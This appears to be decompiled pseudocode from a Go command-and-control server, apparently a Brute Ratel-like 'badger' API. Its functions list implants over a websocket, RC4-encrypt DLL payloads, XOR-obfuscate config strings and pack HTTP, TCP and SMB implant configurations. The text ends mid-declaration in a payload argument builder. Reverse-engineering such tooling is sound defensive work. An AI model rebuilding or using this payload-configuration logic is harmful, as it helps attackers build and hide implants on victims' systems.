
/* ---- main.br_list_bgr  @ ./brute_badger_api.go:85  ---- */
// main.br_list_bgr
__int64 __golang main.br_list_bgr(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  __int64 v3; // rax
  __int64 v4; // rax
  _QWORD *v5; // rax
  void *v6; // rcx
  void **v7; // r11
  __int64 v8; // rbx
  _QWORD *v9; // rax
  void *v10; // rdx
  _QWORD *v11; // rax
  void *v12; // rcx
  _QWORD *v13; // rax
  __int64 v14; // rdx
  void **v15; // r11
  _QWORD *v16; // rax
  __int64 v17; // rcx
  void **v18; // r11
  __int64 v20; // [rsp+30h] [rbp-A0h]
  __int64 v21; // [rsp+38h] [rbp-98h]
  __int64 v22; // [rsp+40h] [rbp-90h]
  void *v23; // [rsp+48h] [rbp-88h]
  __int64 v24; // [rsp+50h] [rbp-80h]
  __int64 v25; // [rsp+58h] [rbp-78h]
  __int64 v26; // [rsp+60h] [rbp-70h]
  _QWORD v27[13]; // [rsp+68h] [rbp-68h] BYREF
  __int64 v28; // [rsp+D8h] [rbp+8h]
  __int64 v29; // [rsp+E0h] [rbp+10h]

  while ( (unsigned __int64)&v27[5] <= *(_QWORD *)(v2 + 16) )
  {
    v28 = a1;
    v29 = a2;
    runtime.morestack_noctxt();
    a1 = v28;
    a2 = v29;
  }
  v26 = a2;
  v21 = a1;
  v3 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
  if ( (_DWORD)v3 != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v24 = runtime.makemap_small(v3);
  memset(v27, 0, 96);
  v4 = runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B590B0, v27);
  while ( v27[0] != 0 )
  {
    v20 = *(_QWORD *)v27[1];
    v23 = *(void **)(v27[1] + 8LL);
    v5 = (_QWORD *)runtime.mapassign_faststr(
                     &`RTYPE_map[string]interface {}`,
                     v24,
                     *(_QWORD *)v27[0],
                     *(_QWORD *)(v27[0] + 8LL));
    *v5 = v20;
    if ( dword_B89DB0 != 0 )
    {
      v7 = runtime.gcWriteBarrier2();
      v6 = v23;
      *v7 = v23;
      v7[1] = (void *)v5[1];
    }
    else
    {
      v6 = v23;
    }
    v5[1] = v6;
    v4 = runtime.mapiternext(v27);
  }
  v8 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v8 != 0 )
    v4 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v8);
  v22 = runtime.makemap_small(v4);
  v9 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v22, "access", 6);
  *v9 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v10 = (void *)v9[1];
    *runtime.gcWriteBarrier1() = v10;
  }
  v9[1] = &unk_B2D6C8;
  v11 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v22, "status", 6);
  *v11 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v12 = (void *)v11[1];
    *runtime.gcWriteBarrier1() = v12;
  }
  v11[1] = &unk_B2D6C8;
  v25 = runtime.convT64(v21);
  v13 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v22, "task", 4);
  *v13 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v15 = runtime.gcWriteBarrier2();
    v14 = v25;
    *v15 = (void *)v25;
    v15[1] = (void *)v13[1];
  }
  else
  {
    v14 = v25;
  }
  v13[1] = v14;
  v16 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v22, "badgers", 7);
  *v16 = &`RTYPE_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v18 = runtime.gcWriteBarrier2();
    v17 = v24;
    *v18 = (void *)v24;
    v18[1] = (void *)v16[1];
  }
  else
  {
    v17 = v24;
  }
  v16[1] = v17;
  return main.write_websocket(v26, v22);
}


/* ---- main.rc4EncryptEncodeToString  @ ./brute_badger_api.go:99  ---- */
// main.rc4EncryptEncodeToString
__int64 __golang main.rc4EncryptEncodeToString(
        uint8 *a1,
        signed __int64 a2,
        signed __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        char a7)
{
  __int64 v7; // r14
  `crypto/rc4.Cipher` *v9; // [rsp+0h] [rbp-18h]
  uint8 *v10; // [rsp+8h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+18h] [rbp+0h] BYREF
  uint8 *v12; // [rsp+20h] [rbp+8h]
  uint8 *v13; // [rsp+20h] [rbp+8h]
  signed __int64 v14; // [rsp+28h] [rbp+10h]
  signed __int64 v15; // [rsp+28h] [rbp+10h]
  signed __int64 v16; // [rsp+30h] [rbp+18h]
  signed __int64 v17; // [rsp+30h] [rbp+18h]
  __int64 v18; // [rsp+38h] [rbp+20h]
  __int64 v19; // [rsp+40h] [rbp+28h]
  __int64 v20; // [rsp+48h] [rbp+30h]
  char v21; // [rsp+50h] [rbp+38h]
  char v22; // [rsp+50h] [rbp+38h]
  `[]uint8` v23; // 0:rsi.24
  `[]uint8` v24; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v7 + 16) )
  {
    v13 = a1;
    v15 = a2;
    v17 = a3;
    v18 = a4;
    v19 = a5;
    v20 = a6;
    v22 = a7;
    runtime.morestack_noctxt();
    a1 = v13;
    a2 = v15;
    a3 = v17;
    a4 = v18;
    a5 = v19;
    a6 = v20;
    a7 = v22;
  }
  v21 = a7;
  v16 = a3;
  v14 = a2;
  v12 = a1;
  v9 = (`crypto/rc4.Cipher` *)`crypto/rc4.NewCipher`(a4, a5, a6);
  v10 = (uint8 *)runtime.makeslice(&RTYPE_uint8, v14, v14);
  v24.array = v10;
  v24.len = v14;
  v24.cap = v14;
  v23.array = v12;
  v23.len = v14;
  v23.cap = v16;
  `crypto/rc4.(*Cipher).XORKeyStream`(v9, v24, v23);
  if ( v21 != 0 )
    return `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v10, v14, v14);
  else
    return runtime.slicebytetostring(0, v10, v14);
}


/* ---- main.rc4EncryptDllToBytes  @ ./brute_badger_api.go:109  ---- */
// main.rc4EncryptDllToBytes
_3__QWORDs __golang main.rc4EncryptDllToBytes(
        uint8 *a1,
        signed __int64 a2,
        signed __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6)
{
  __int64 v6; // r14
  `crypto/rc4.Cipher` *v10; // [rsp+0h] [rbp-18h]
  uint8 *v11; // [rsp+8h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+18h] [rbp+0h] BYREF
  uint8 *v13; // [rsp+20h] [rbp+8h]
  uint8 *v14; // [rsp+20h] [rbp+8h]
  signed __int64 v15; // [rsp+28h] [rbp+10h]
  signed __int64 v16; // [rsp+28h] [rbp+10h]
  signed __int64 v17; // [rsp+30h] [rbp+18h]
  signed __int64 v18; // [rsp+30h] [rbp+18h]
  __int64 v19; // [rsp+38h] [rbp+20h]
  __int64 v20; // [rsp+40h] [rbp+28h]
  __int64 v21; // [rsp+48h] [rbp+30h]
  `[]uint8` v22; // 0:rsi.24
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8
  `[]uint8` v24; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v6 + 16) )
  {
    v14 = a1;
    v16 = a2;
    v18 = a3;
    v19 = a4;
    v20 = a5;
    v21 = a6;
    runtime.morestack_noctxt();
    a1 = v14;
    a2 = v16;
    a3 = v18;
    a4 = v19;
    a5 = v20;
    a6 = v21;
  }
  v17 = a3;
  v15 = a2;
  v13 = a1;
  v10 = (`crypto/rc4.Cipher` *)`crypto/rc4.NewCipher`(a4, a5, a6);
  v11 = (uint8 *)runtime.makeslice(&RTYPE_uint8, v15, v15);
  v24.array = v11;
  v24.len = v15;
  v24.cap = v15;
  v22.array = v13;
  v22.len = v15;
  v22.cap = v17;
  `crypto/rc4.(*Cipher).XORKeyStream`(v10, v24, v22);
  result._0 = v11;
  result._1 = v15;
  result._2 = v15;
  return result;
}


/* ---- main.pack_config_buffer  @ ./brute_badger_api.go:116  ---- */
// main.pack_config_buffer
_3__QWORDs __golang main.pack_config_buffer(bytes.Buffer *a1, __int64 a2, __int64 a3, __int64 a4)
{
  __int64 v4; // r14
  uint8 *v5; // rax
  signed __int64 v6; // rcx
  signed __int64 v7; // rbx
  signed __int64 i; // rdx
  unsigned __int64 len; // rcx
  unsigned __int64 off; // rax
  unsigned __int64 v11; // rcx
  unsigned __int64 v12; // rdi
  void *tab; // rbx
  __int16 v17; // [rsp+0h] [rbp-46h] BYREF
  int v18; // [rsp+2h] [rbp-44h] BYREF
  signed __int64 v19; // [rsp+6h] [rbp-40h]
  signed __int64 v20; // [rsp+Eh] [rbp-38h]
  char v21[32]; // [rsp+16h] [rbp-30h] BYREF
  uint8 *v22; // [rsp+36h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+46h] [rbp+0h] BYREF
  `*bytes.Buffer` v24; // [rsp+4Eh] [rbp+8h]
  `*bytes.Buffer` v25; // [rsp+4Eh] [rbp+8h]
  __int64 v26; // [rsp+56h] [rbp+10h]
  __int64 v27; // [rsp+5Eh] [rbp+18h]
  __int64 v28; // [rsp+66h] [rbp+20h]
  __int64 v29; // [rsp+66h] [rbp+20h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8
  `[]uint8` v31; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v4 + 16) )
  {
    v25 = a1;
    v26 = a2;
    v27 = a3;
    v29 = a4;
    runtime.morestack_noctxt();
    a1 = v25;
    a2 = v26;
    a3 = v27;
    a4 = v29;
  }
  v28 = a4;
  v24 = a1;
  v5 = (uint8 *)runtime.stringtoslicebyte(v21);
  for ( i = 0; v7 > i; ++i )
    v5[i] ^= v7;
  v19 = v7;
  v20 = v6;
  v22 = v5;
  switch ( v28 )
  {
    case 8LL:
      `encoding/binary.Write`(
        `go.itab.*bytes.Buffer,*io.Writer`,
        v24,
        `go.itab.*binary.littleEndian,*binary.ByteOrder`,
        &unk_B89820,
        &RTYPE_uint8,
        (char *)&unk_B2D6C0 + 8 * (unsigned __int8)v7);
      v5 = v22;
      v6 = v20;
      v7 = v19;
      break;
    case 16LL:
      v17 = v7;
      `encoding/binary.Write`(
        `go.itab.*bytes.Buffer,*io.Writer`,
        v24,
        `go.itab.*binary.littleEndian,*binary.ByteOrder`,
        &unk_B89820,
        &RTYPE_uint16,
        &v17);
      v5 = v22;
      v6 = v20;
      v7 = v19;
      break;
    case 32LL:
      v18 = v7;
      `encoding/binary.Write`(
        `go.itab.*bytes.Buffer,*io.Writer`,
        v24,
        `go.itab.*binary.littleEndian,*binary.ByteOrder`,
        &unk_B89820,
        &RTYPE_uint32,
        &v18);
      v5 = v22;
      v6 = v20;
      v7 = v19;
      break;
    default:
      break;
  }
  v31.cap = v6;
  v31.len = v7;
  v31.array = v5;
  tab = `bytes.(*Buffer).Write`(v24, v31)._1.tab;
  len = v24->buf.len;
  off = v24->off;
  if ( off > len )
    runtime.panicSliceB(off, tab);
  v11 = len - off;
  v12 = v24->buf.cap - off;
  result._0 = &v24->buf.array[((__int64)(off - v24->buf.cap) >> 63) & off];
  result._1 = v11;
  result._2 = v12;
  return result;
}


/* ---- main.pack_config_int  @ ./brute_badger_api.go:132  ---- */
// main.pack_config_int
_3__QWORDs __golang main.pack_config_int(_QWORD *a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  unsigned __int64 v4; // rcx
  unsigned __int64 v5; // rdx
  unsigned __int64 v6; // r8
  __int16 v10; // [rsp+0h] [rbp-Eh] BYREF
  _DWORD v11[3]; // [rsp+2h] [rbp-Ch] BYREF
  _UNKNOWN *retaddr; // [rsp+Eh] [rbp+0h] BYREF
  _QWORD *v13; // [rsp+16h] [rbp+8h]
  _QWORD *v14; // [rsp+16h] [rbp+8h]
  __int64 v15; // [rsp+1Eh] [rbp+10h]
  __int64 v16; // [rsp+26h] [rbp+18h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v3 + 16) )
  {
    v14 = a1;
    v15 = a2;
    v16 = a3;
    runtime.morestack_noctxt();
    a1 = v14;
    a2 = v15;
    a3 = v16;
  }
  v13 = a1;
  switch ( a3 )
  {
    case 8LL:
      `encoding/binary.Write`(
        `go.itab.*bytes.Buffer,*io.Writer`,
        a1,
        `go.itab.*binary.littleEndian,*binary.ByteOrder`,
        &unk_B89820,
        &RTYPE_uint8,
        (char *)&unk_B2D6C0 + 8 * ((unsigned __int8)a2 ^ 8u));
      a1 = v13;
      break;
    case 16LL:
      v10 = a2 ^ 0x10;
      `encoding/binary.Write`(
        `go.itab.*bytes.Buffer,*io.Writer`,
        a1,
        `go.itab.*binary.littleEndian,*binary.ByteOrder`,
        &unk_B89820,
        &RTYPE_uint16,
        &v10);
      a1 = v13;
      break;
    case 32LL:
      v11[0] = a2 ^ 0x20;
      `encoding/binary.Write`(
        `go.itab.*bytes.Buffer,*io.Writer`,
        a1,
        `go.itab.*binary.littleEndian,*binary.ByteOrder`,
        &unk_B89820,
        &RTYPE_uint32,
        v11);
      a1 = v13;
      break;
    default:
      break;
  }
  v4 = a1[1];
  v5 = a1[3];
  if ( v5 > v4 )
    runtime.panicSliceB(a1[3], a2);
  v6 = a1[2] - v5;
  result._0 = *a1 + (((__int64)(v5 - a1[2]) >> 63) & v5);
  result._1 = v4 - v5;
  result._2 = v6;
  return result;
}


/* ---- main.build_http_config  @ ./brute_badger_api.go:143  ---- */
// main.build_http_config
_3__QWORDs __golang main.build_http_config(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        char a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9,
        __int64 a10,
        __int64 a11,
        __int64 a12,
        __int64 a13,
        __int64 a14,
        __int64 a15,
        __int64 a16,
        __int64 a17,
        __int64 a18,
        __int64 a19,
        __int64 a20,
        __int64 a21,
        __int64 a22,
        __int64 a23,
        __int64 a24,
        __int64 a25,
        __int64 a26,
        __int64 a27,
        __int64 a28,
        __int64 a29,
        __int64 a30,
        __int64 a31,
        __int64 a32,
        __int64 a33,
        __int64 a34,
        __int64 a35,
        __int64 a36,
        __int64 a37,
        __int64 a38,
        __int64 a39,
        __int64 a40,
        __int64 a41,
        __int64 a42,
        __int64 a43,
        __int64 a44,
        __int64 a45,
        __int64 a46,
        __int64 a47,
        __int64 a48,
        __int64 a49,
        __int64 a50,
        __int64 a51,
        __int64 a52,
        __int64 a53,
        __int64 a54,
        __int64 a55,
        __int64 a56,
        __int64 a57,
        __int64 a58,
        __int64 a59,
        __int64 a60,
        __int64 a61,
        __int64 a62)
{
  __int64 v62; // r14
  unsigned __int64 off; // rax
  unsigned __int64 len; // rbx
  _UNKNOWN *retaddr; // [rsp+10h] [rbp+0h] BYREF
  __int64 v69; // [rsp+1C0h] [rbp+1B0h]
  __int64 v70; // [rsp+1C0h] [rbp+1B0h]
  __int64 v71; // [rsp+1C8h] [rbp+1B8h]
  __int64 v72; // [rsp+1C8h] [rbp+1B8h]
  __int64 v73; // [rsp+1D0h] [rbp+1C0h]
  __int64 v74; // [rsp+1D0h] [rbp+1C0h]
  char v75; // [rsp+1D8h] [rbp+1C8h]
  char v76; // [rsp+1D8h] [rbp+1C8h]
  bytes.Buffer *p_bytes.Buffer; // 0:^30.8
  _3__QWORDs v78; // 0:kr400_24.24
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v62 + 16) )
  {
    v70 = a1;
    v72 = a2;
    v74 = a3;
    v76 = a4;
    runtime.morestack_noctxt();
    a1 = v70;
    a2 = v72;
    a3 = v74;
    a4 = v76;
  }
  v75 = a4;
  v71 = a2;
  v69 = a1;
  v73 = a3;
  p_bytes.Buffer = (bytes.Buffer *)runtime.newobject(&RTYPE_bytes.Buffer);
  main.pack_config_int(p_bytes.Buffer, a10, 8);
  main.pack_config_int(p_bytes.Buffer, a11, 8);
  main.pack_config_int(p_bytes.Buffer, a12, 8);
  main.pack_config_int(p_bytes.Buffer, a13, 8);
  main.pack_config_int(p_bytes.Buffer, a14, 8);
  main.pack_config_int(p_bytes.Buffer, a15, 8);
  main.pack_config_int(p_bytes.Buffer, a16, 32);
  main.pack_config_int(p_bytes.Buffer, a17, 8);
  main.pack_config_int(p_bytes.Buffer, a18, 16);
  main.pack_config_int(p_bytes.Buffer, a19, 16);
  main.pack_config_int(p_bytes.Buffer, a20, 16);
  main.pack_config_buffer(p_bytes.Buffer, a21, a22, 32);
  main.pack_config_buffer(p_bytes.Buffer, a23, a24, 32);
  main.pack_config_buffer(p_bytes.Buffer, a25, a26, 16);
  main.pack_config_buffer(p_bytes.Buffer, a27, a28, 16);
  main.pack_config_buffer(p_bytes.Buffer, a29, a30, 16);
  main.pack_config_buffer(p_bytes.Buffer, a31, a32, 16);
  main.pack_config_buffer(p_bytes.Buffer, a33, a34, 16);
  main.pack_config_buffer(p_bytes.Buffer, a35, a36, 16);
  main.pack_config_buffer(p_bytes.Buffer, a37, a38, 16);
  main.pack_config_buffer(p_bytes.Buffer, a39, a40, 32);
  main.pack_config_buffer(p_bytes.Buffer, a41, a42, 32);
  main.pack_config_buffer(p_bytes.Buffer, a43, a44, 32);
  main.pack_config_buffer(p_bytes.Buffer, a45, a46, 32);
  main.pack_config_buffer(p_bytes.Buffer, a47, a48, 32);
  main.pack_config_buffer(p_bytes.Buffer, a49, a50, 16);
  main.pack_config_buffer(p_bytes.Buffer, a51, a52, 16);
  main.pack_config_buffer(p_bytes.Buffer, a53, a54, 16);
  main.pack_config_buffer(p_bytes.Buffer, a55, a56, 8);
  main.pack_config_buffer(p_bytes.Buffer, a57, a58, 8);
  main.pack_config_buffer(p_bytes.Buffer, a59, a60, 32);
  main.pack_config_buffer(p_bytes.Buffer, a61, a62, 32);
  off = p_bytes.Buffer->off;
  len = p_bytes.Buffer->buf.len;
  if ( len < off )
    runtime.panicSliceB(off, len);
  result._2 = p_bytes.Buffer->buf.cap - off;
  result._1 = len - off;
  result._0 = &p_bytes.Buffer->buf.array[off & ((__int64)(off - p_bytes.Buffer->buf.cap) >> 63)];
  if ( v75 != 0 )
  {
    v78 = main.rc4EncryptDllToBytes((uint8 *)result._0, result._1, result._2, v69, v71, v73);
    result._0 = v78._0;
    result._1 = v78._1;
    result._2 = v78._2;
  }
  return result;
}


/* ---- main.build_tcp_config  @ ./brute_badger_api.go:184  ---- */
// main.build_tcp_config
_3__QWORDs __golang main.build_tcp_config(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        char a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9,
        __int64 a10,
        __int64 a11,
        __int64 a12,
        __int64 a13,
        __int64 a14,
        __int64 a15,
        __int64 a16,
        __int64 a17,
        __int64 a18,
        __int64 a19,
        __int64 a20)
{
  __int64 v20; // r14
  unsigned __int64 off; // rax
  unsigned __int64 len; // rbx
  _UNKNOWN *retaddr; // [rsp+10h] [rbp+0h] BYREF
  __int64 v27; // [rsp+70h] [rbp+60h]
  __int64 v28; // [rsp+70h] [rbp+60h]
  __int64 v29; // [rsp+78h] [rbp+68h]
  __int64 v30; // [rsp+78h] [rbp+68h]
  __int64 v31; // [rsp+80h] [rbp+70h]
  __int64 v32; // [rsp+80h] [rbp+70h]
  char v33; // [rsp+88h] [rbp+78h]
  char v34; // [rsp+88h] [rbp+78h]
  bytes.Buffer *p_bytes.Buffer; // 0:^30.8
  _3__QWORDs v36; // 0:kr100_24.24
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v20 + 16) )
  {
    v28 = a1;
    v30 = a2;
    v32 = a3;
    v34 = a4;
    runtime.morestack_noctxt();
    a1 = v28;
    a2 = v30;
    a3 = v32;
    a4 = v34;
  }
  v33 = a4;
  v29 = a2;
  v27 = a1;
  v31 = a3;
  p_bytes.Buffer = (bytes.Buffer *)runtime.newobject(&RTYPE_bytes.Buffer);
  main.pack_config_int(p_bytes.Buffer, a10, 8);
  main.pack_config_int(p_bytes.Buffer, a11, 32);
  main.pack_config_int(p_bytes.Buffer, a12, 8);
  main.pack_config_int(p_bytes.Buffer, a13, 16);
  main.pack_config_int(p_bytes.Buffer, a14, 16);
  main.pack_config_buffer(p_bytes.Buffer, a15, a16, 16);
  main.pack_config_buffer(p_bytes.Buffer, a17, a18, 8);
  main.pack_config_buffer(p_bytes.Buffer, a19, a20, 8);
  off = p_bytes.Buffer->off;
  len = p_bytes.Buffer->buf.len;
  if ( len < off )
    runtime.panicSliceB(off, len);
  result._2 = p_bytes.Buffer->buf.cap - off;
  result._1 = len - off;
  result._0 = &p_bytes.Buffer->buf.array[off & ((__int64)(off - p_bytes.Buffer->buf.cap) >> 63)];
  if ( v33 != 0 )
  {
    v36 = main.rc4EncryptDllToBytes((uint8 *)result._0, result._1, result._2, v27, v29, v31);
    result._0 = v36._0;
    result._1 = v36._1;
    result._2 = v36._2;
  }
  return result;
}


/* ---- main.build_smb_config  @ ./brute_badger_api.go:201  ---- */
// main.build_smb_config
_3__QWORDs __golang main.build_smb_config(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        char a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9,
        __int64 a10,
        __int64 a11,
        __int64 a12,
        __int64 a13,
        __int64 a14,
        __int64 a15,
        __int64 a16,
        __int64 a17,
        __int64 a18,
        __int64 a19)
{
  __int64 v19; // r14
  unsigned __int64 off; // rax
  unsigned __int64 len; // rbx
  _UNKNOWN *retaddr; // [rsp+10h] [rbp+0h] BYREF
  __int64 v26; // [rsp+68h] [rbp+58h]
  __int64 v27; // [rsp+68h] [rbp+58h]
  __int64 v28; // [rsp+70h] [rbp+60h]
  __int64 v29; // [rsp+70h] [rbp+60h]
  __int64 v30; // [rsp+78h] [rbp+68h]
  __int64 v31; // [rsp+78h] [rbp+68h]
  char v32; // [rsp+80h] [rbp+70h]
  char v33; // [rsp+80h] [rbp+70h]
  bytes.Buffer *p_bytes.Buffer; // 0:^30.8
  _3__QWORDs v35; // 0:krE8_24.24
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v19 + 16) )
  {
    v27 = a1;
    v29 = a2;
    v31 = a3;
    v33 = a4;
    runtime.morestack_noctxt();
    a1 = v27;
    a2 = v29;
    a3 = v31;
    a4 = v33;
  }
  v32 = a4;
  v28 = a2;
  v26 = a1;
  v30 = a3;
  p_bytes.Buffer = (bytes.Buffer *)runtime.newobject(&RTYPE_bytes.Buffer);
  main.pack_config_int(p_bytes.Buffer, a10, 8);
  main.pack_config_int(p_bytes.Buffer, a11, 32);
  main.pack_config_int(p_bytes.Buffer, a12, 8);
  main.pack_config_int(p_bytes.Buffer, a13, 16);
  main.pack_config_buffer(p_bytes.Buffer, a14, a15, 16);
  main.pack_config_buffer(p_bytes.Buffer, a16, a17, 8);
  main.pack_config_buffer(p_bytes.Buffer, a18, a19, 8);
  off = p_bytes.Buffer->off;
  len = p_bytes.Buffer->buf.len;
  if ( len < off )
    runtime.panicSliceB(off, len);
  result._2 = p_bytes.Buffer->buf.cap - off;
  result._1 = len - off;
  result._0 = &p_bytes.Buffer->buf.array[off & ((__int64)(off - p_bytes.Buffer->buf.cap) >> 63)];
  if ( v32 != 0 )
  {
    v35 = main.rc4EncryptDllToBytes((uint8 *)result._0, result._1, result._2, v26, v28, v30);
    result._0 = v35._0;
    result._1 = v35._1;
    result._2 = v35._2;
  }
  return result;
}


/* ---- main.payload_arg_builder  @ ./brute_badger_api.go:217  ---- */
// main.payload_arg_builder
_9__QWORDs__QWORD_x15 __golang main.payload_arg_builder(
        void *a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        unsigned __int8 a8,
        __int64 a9,
        __int64 a10,
        __int64 a11,
        unsigned __int64 a12,
        __int64 a13)
{
  __int64 v13; // r14
  unsigned __int64 v14; // rdx
  unsigned __int64 v15; // rdx
  time.Location *v16; // r9
  RTYPE *v17; // rdx
  __int64 v18; // rsi
  unsigned __int32 v19; // r8d
  __int64 v20; // r8
  __int64 v21; // rbx
  __int64 v22; // rax
  __int64 i; // rcx
  __int64 v33; // r10
  __int64 v34; // rcx
  __int64 v35; // r11
  __int64 v36; // r12
  unsigned __int64 v37; // rbx
  __int64 v38; // rcx
  __int64 v39; // r10
  void *v40; // rdi
  void **v41; // r11
  __int64 *v42; // rdx
  __int64 v43; // r9
  __int64 v44; // rdx
  RTYPE *v45; // rsi
  __int64 v46; // rbx
  __int64 v47; // rdi
  __int64 v48; // rax
  __int64 v49; // rsi
  __int64 v50; // r8
  __int64 v51; // r15
  __int64 v52; // r13
  __int64 *v53; // rax
  __int64 v54; // rbx
  __int64 v55; // rax
  bool v56; // zf
  unsigned __int32 v57; // edx
  __int64 v58; // rax
  unsigned __int32 v59; // edx
  __int64 v60; // rax
  unsigned __int32 v61; // edx
  __int64 v62; // rax
  unsigned __int32 v63; // edx
  __int64 v64; // rax
  unsigned __int32 v65; // edx
  __int64 v66; // rax
  unsigned __int32 v67; // edx
  __int64 v68; // rax
  unsigned __int32 v69; // ecx
  unsigned __int32 v70; // edx
  __int64 v71; // rax
  time.Location *v72; // rdx
  unsigned __int64 v73; // r8
  int64 v74; // r10
  uint64 wall; // r9
  __int64 v76; // rbx
  __int64 v77; // rax
  __int64 *v78; // rdx
  __int64 v79; // rsi
  __int64 v80; // rdx
  __int64 v81; // rdx
  _QWORD *v82; // rdx
  __int64 v83; // rax
  __int64 *v84; // rdx
  __int64 v85; // rsi
  __int64 v86; // rdx
  __int64 *v87; // rdx
  __int64 v88; // r8
  unsigned __int64 v89; // rdx
  __int64 *v90; // rdx
  __int64 v91; // rsi
  __int64 v92; // rdx
  __int64 *v93; // rdx
  __int64 v94; // rsi
  __int64 v95; // rdx
  __int64 *v96; // rdx
  __int64 v97; // r8
  __int64 v98; // rdx
  __int64 *v99; // rdx
  __int64 v100; // r8
  __int64 v101; // rdx
  __int64 v102; // rax
  __int64 *v103; // rdx
  __int64 v104; // r8
  __int64 v105; // rdx
  __int64 v106; // rax
  bool v107; // zf
  double *v108; // rsi
  double v109; // xmm0_8
  __int64 v110; // rdx
  double *v111; // rsi
  double v112; // xmm0_8
  __int64 v113; // rdx
  double *v114; // rsi
  double v115; // xmm0_8
  __int64 v116; // rdx
  __int64 v117; // rsi
  char v118; // al
  __int64 v119; // rcx
  __int64 v120; // rdx
  __int64 v121; // rbx
  _QWORD *v122; // rdx
  RTYPE *v123; // rax
  RTYPE *v124; // rsi
  bool v125; // zf
  __int64 v126; // rbx
  char v127; // cl
  char v128; // al
  char v129; // cl
  char v130; // al
  __int64 v131; // rbx
  __int64 v132; // rax
  __int64 v133; // rbx
  int v134; // r10d
  void **v135; // r11
  void **v136; // rax
  unsigned __int64 v137; // rcx
  void *v138; // rdx
  void **v139; // rbx
  __int64 v140; // rax
  void **v141; // rax
  void *v142; // rdx
  __int64 v143; // r9
  __int64 v144; // rax
  __int64 v145; // rax
  __int64 v146; // rbx
  __int64 v147; // rax
  int v148; // r8d
  __int64 v149; // rcx
  unsigned __int32 v150; // edx
  __int64 v151; // rax
  __int64 v152; // rbx
  __int64 v153; // rax
  uint8 *v154; // rcx
  void **v155; // r11
  __int64 v156; // r13
  bool v157; // zf
  bool v158; // zf
  double *v159; // rsi
  double v160; // xmm0_8
  __int64 *v161; // rdx
  __int64 v162; // rsi
  __int64 v163; // rdx
  __int64 *v164; // rdx
  __int64 v165; // rsi
  __int64 v166; // rdx
  __int64 *v167; // rdx
  __int64 v168; // rsi
  __int64 v169; // rdx
  __int64 *v170; // rdx
  __int64 v171; // rsi
  __int64 v172; // rdx
  __int64 *v173; // rdx
  __int64 v174; // rsi
  __int64 v175; // rdx
  __int64 *v176; // rdx
  __int64 v177; // rax
  __int64 v178; // rdx
  unsigned __int32 v179; // r12d
  __int64 v180; // rcx
  void *v181; // rbx
  __int64 v182; // rdi
  double *v183; // rsi
  double v184; // xmm0_8
  __int64 v185; // rsi
  _QWORD *v186; // rdx
  __int64 v187; // rbx
  __int64 *v188; // rdx
  __int64 v189; // rsi
  __int64 v190; // rdx
  __int64 *v191; // rdx
  __int64 v192; // rsi
  __int64 v193; // rdx
  _QWORD *v194; // rdx
  __int64 v195; // r8
  _QWORD *v196; // rdx
  __int64 v197; // r8
  _QWORD *v198; // rdx
  __int64 v199; // r8
  _QWORD *v200; // rdx
  __int64 v201; // r8
  _QWORD *v202; // rdx
  __int64 v203; // r8
  _QWORD *v204; // rdx
  __int64 v205; // r8
  __int64 v206; // rcx
  bool v207; // zf
  bool v208; // zf
  __int64 *v209; // rdx
  __int64 v210; // r8
  __int64 v211; // rdx
  RTYPE *v212; // r8
  __int64 v213; // r9
  __int64 v214; // r10
  __int64 v215; // r11
  __int64 v216; // rsi
  __int64 v217; // rax
  __int64 v218; // rbx
  __int64 v219; // rcx
  const char *v220; // rsi
  unsigned __int64 v221; // rcx
  unsigned __int64 v222; // rdx
  __int64 v223; // rsi
  void *v224; // rdi
  __int64 v225; // r8
  const char *v226; // r9
  RTYPE *v227; // r8
  __int64 v228; // r9
  __int64 v229; // r10
  __int64 v230; // r11
  __int64 *v231; // rdx
  __int64 v232; // rsi
  __int64 v233; // rbx
